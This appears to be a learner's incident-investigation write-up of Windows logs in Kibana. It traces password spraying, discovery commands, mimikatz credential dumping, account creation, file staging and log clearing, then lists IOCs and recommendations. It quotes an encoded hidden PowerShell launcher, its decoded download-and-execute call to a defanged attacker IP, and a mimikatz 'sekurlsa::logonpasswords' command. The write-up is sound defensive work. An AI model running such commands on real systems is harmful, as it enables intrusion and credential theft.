# Windows log kibana investigation

              Windows log Kibana investigation 

Title: Windows log Kibana investigation

Analyst: Savon Masters 

Date: 12/03/2026

              Summary
              
I got an alert for a numerical number of attacks that happened on the window network logs. I investigated to see if the alerts were accurate. 

              Investigation 		
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/82aa64dacb0371345d3f4fdd31c7c9a8ae38e34f/image22.png)
//

I looked and there were 648 logs in the set and it lasted between “June 14th 2026 8:00 pm and June 17th 6:00 pm”. I wanted to see the most amount of event codes so I looked at event.code and I started with “failed logins 4625”. 

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/86fa7f3186e4b9d54a272be35d7b62bb4d985566/image8.png)
//


![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/f809da060c38ed0cae0b7b568ce9253bc4d7266d/image2.png)

I then looked at the “failed logins 4625” events and seen that there was one IP address that had a good amount of the events, “203(.)0(.)113(.)77”. I seen that the IP address had attempted to get into the “DC01” account 15 times in under 54 seconds. It is looking like a possible password spraying attack. 

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/1315dfc192ff9825c40618eaab225257c49a280e/image5.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/3eec510d345e0ae1f84fd9948c36175ef071a7d2/image3.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/049e66364860e787ce8e517ff5b42641b099f16b/image13.png)
//


I next looked at “succesful login 4624” events and saw two. I kept going with the DC01 login and saw that the same IP address had successfully login at “June 17th 9:15 am” on the “Irwin.t” account. I looked at other event codes that the DC01 had after 9:15 am and saw “process creation 4688” events. Inside the events there was few discovery commands ran such as “Whoami”, “net usr/domain”, “nltest /dclist:corp.local” and “powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA== “

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/50e74cb47242d06a0a5a229353855c671bf2ca0a/image14.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/e5a40d73fdcb50dfa7eb54d9e96ec67acee706d9/image7.png)
//

I afterwards looked for the “powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA== “ command and was educated that is used to launch powershell with no user, hide the window and encode the data in Base64. The tool cyberchef decoded the message and presented to the screen it said “Iex(New object”.  

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/f809da060c38ed0cae0b7b568ce9253bc4d7266d/image2.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/69c48af2b475f7ac7cc9346b0c07b2f81aea7f69/image10.png)
//

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/315dfaa88be0f774d85791c0567e73889cace40e/image4.png)
The attacker commanded that the system connect back to his IP address by using the command input “ Creating Scriptblock text: IEX (New-Object Net.WebClient).DownloadString('hxxp://203(.)0(.)113(.)77/u/beacon(.)ps1”. 

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/d2c32c495a62e5d8c2671753c13351757c3e1608/image12.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/63211a7859b19e97065cb179a826de05a8c734d6/image21.png)
//

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/0728a31a191d70a1860246a4b73a6974d7b12d52/image9.png)
I went to the successful login event for the “203(.)0(.)113(.)77” on the account of “FS01” and saw that the attacker login at “June 17th 9:22 am” on the account of “Irwin.t”. The command just after the login was the same command the “DC01” account had just ran. 


![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/98e5522040d06960d87e1c20d689252bd049445a/image1.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/5a9c1f826d5b08310ec2194bc100a030db4914b4/image17.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/2bfa8887ac0cfc7955a59f2ef31853c540c33bab/image11.png)
//

I next looked in the network connection events from the FS01 account and saw that the attacker had queried and connected to his IP address “203(.)0(.)117(.)33” that was named “ync.cdn-telemetry(.)net”. 

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/0728a31a191d70a1860246a4b73a6974d7b12d52/image9.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/533317e43c5fd36d312ebd1792b718d7a5a2f0ba/image6.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/87a611bc529eac05798966c288a0ae954a06a208/image25.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/a8b8a6c471650dad8596328dcbc69213db8c40cd/image26.png)
//

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/50e74cb47242d06a0a5a229353855c671bf2ca0a/image14.png)
I kept looking at the FS01 events and saw another process creation event. The process that was done in the command line was “\Windows\Temp\svc32.exe sekurlsa::logonpasswords”. Collecting both the hash and information from online sources I now read that the “svc32.exe” was the “mimikatz” malware and the “sekurlsa::logonpasswords” searched the system for all credentials. The attacker created a file for the taken credentials from the system named “lsass.dmp” 

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/17b8c8ee80936239a9d831ebe1d61d0164de3660/image15.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/3f025d67bb5f54f918bca8dd0553357f3f5ea616/image28.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/fc10871d73f588b4db1c847f0b11bdc3fcc92c27/image19.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/96f657cba09ebf863a1d44fa416ce669ec14f307/image23.png)
//

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/787f650d199976094530c91e926e6e2510387c6d/image16.png)
The credentials that were stolen were then used to login the “svc_sql” account on “June 17th 9:34 am”. The attackers made special privileges assigned to the account “svc_sql”, created a new account “svc_backup”, reset the password of the account and added the account to the Administrators security group. 

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/eb14877c597e2b689e2901e5faeb5d53554a1373/image18.png)
Now the attacker drops another malware in the command line “C:\Windows\Temp\svc.exe” called “eicar(.)com”. 


![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/7bd4db5da74d1f16506b2ebed3fbb0ba0cf9b211/image20.png)

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/96f657cba09ebf863a1d44fa416ce669ec14f307/image23.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/f9180f8725515f3d9d333d82c9382105fa1ea773/image24.png)

![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/dc28c2911de6d9bf2f6d2dbdcd9a0872ea189953/image27.png)
![image alt](https://github.com/SavonMasters/Windows-Kibana-log-investigation/blob/3f025d67bb5f54f918bca8dd0553357f3f5ea616/image28.png)
Finally, the attacker sent in the command “Windows\Temp\archive.7z \\FS01\Finance\*” , the goal of this command is to extract the finance department files into a zip file. A network swap for the zip file to the IP address “203(.)0(.)113(.)88” was made and then the audit log was cleared right after the attacks took place.

						Summary
Working with these logs I can completely say that an attack took place. It in whole lasted from “9:15 am to 9:52 am” with accounts involved “Irwin.t”, “DC01”, “FS01”, “svc_sql”, and “svc_backup” and strategies used were password spraying, process creation, file creation. discovery,  payload dropped, encryption, command and control, exfiltration, account creation, lateral movement, and defense evasion. 

						IOCS
The “Irwin.t” account attempting to get in the “DC01” account 15 times in 54 seconds.
The “Irwin.t” account login to the “DC01” at “June 17th 9:15 am” account after a high amount of unsuccessful attempts. 
The “DC01” account running discovery commands after it was login on the network. 
The “DC01” running the command “powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA== “ to connect back to his IP address of “203(.)0(.)113(.)77” that resolved to “ync.cdn-telemetry(.)net”. 
The “Irwin.t” account login to the “FS01” account at “June 17th 9:22 am”. 
The “FS01” account using one command called  “\Windows\Temp\svc32.exe sekurlsa::logonpasswords” to use the “mimikatz” malware to dump the passwords from the LSASS. 
The mimikatz hash “EAF45BD302BD2CC34C31444B95C6D63F”.
A file being created called “Lsass.dmp”.
The “Irwin.t’ account login to the “svc_sql” after credentials were displayed.
The “svc_sql” account given special privileges, creating a new account “svc_backup”, resetting the password, and adding the account to the Administrators group.
The “FS01” account prompting the command “C:\Windows\Temp\svc.exe” with the “exicar(.)com” malware. 
The “exicar(.)com” malware hash “44D88612FEA8A8F36DE82E1278ABB02F”.
The “FS01” account creating the command “Windows\Temp\archive.7z \\FS01\Finance\*” to extract the finance department information to a file to go away to his domain.
The audit log being cleared.

					Recommendations 
Reset the credentials of the “Irwin.t” account.
Reset the credentials of the “DC01” account.
Create a siem alert for a great numbers of login attempts in under 1 minute. 
Create a siem alert for commands in the command line being ran that are encoded or using unsafe structure. 
Block the IP address “203(.)0(.)113(.)77” and the domain of “ync.cdn-telementry(.)net” 
Review if the IP address “203(.)0(.)113(.)77” is not still beaconing to the system.
Reset the credentials of the “FS01” account. 
Add the “mimikatz” and “exicar(.)com” malware hash to the antivirus software files. 
Reset the credentials of all users that were placed in the Lsass dump.
Delete the “Lsass.dmp” file.
Reset the “svc_sql” account credentials and remove their special privileges.
Delete the “svc_backup” account and remove from the Administrators group. 
Have a plan if any of the finance department information gets leaked and adjust the information if need to resecured. 
Delete the “archive.7z\finance” file. 

`						Things I learned 
The superior advantage an attacker gets if they are able to act inside of a domain account and how it messes with the system when the account is manipulated. 
Being prepared with a plan with siem rules placed on the system to alert on attacks. 
Being detail oriented that all the attackers actions is stated and the system is not weak now on. 
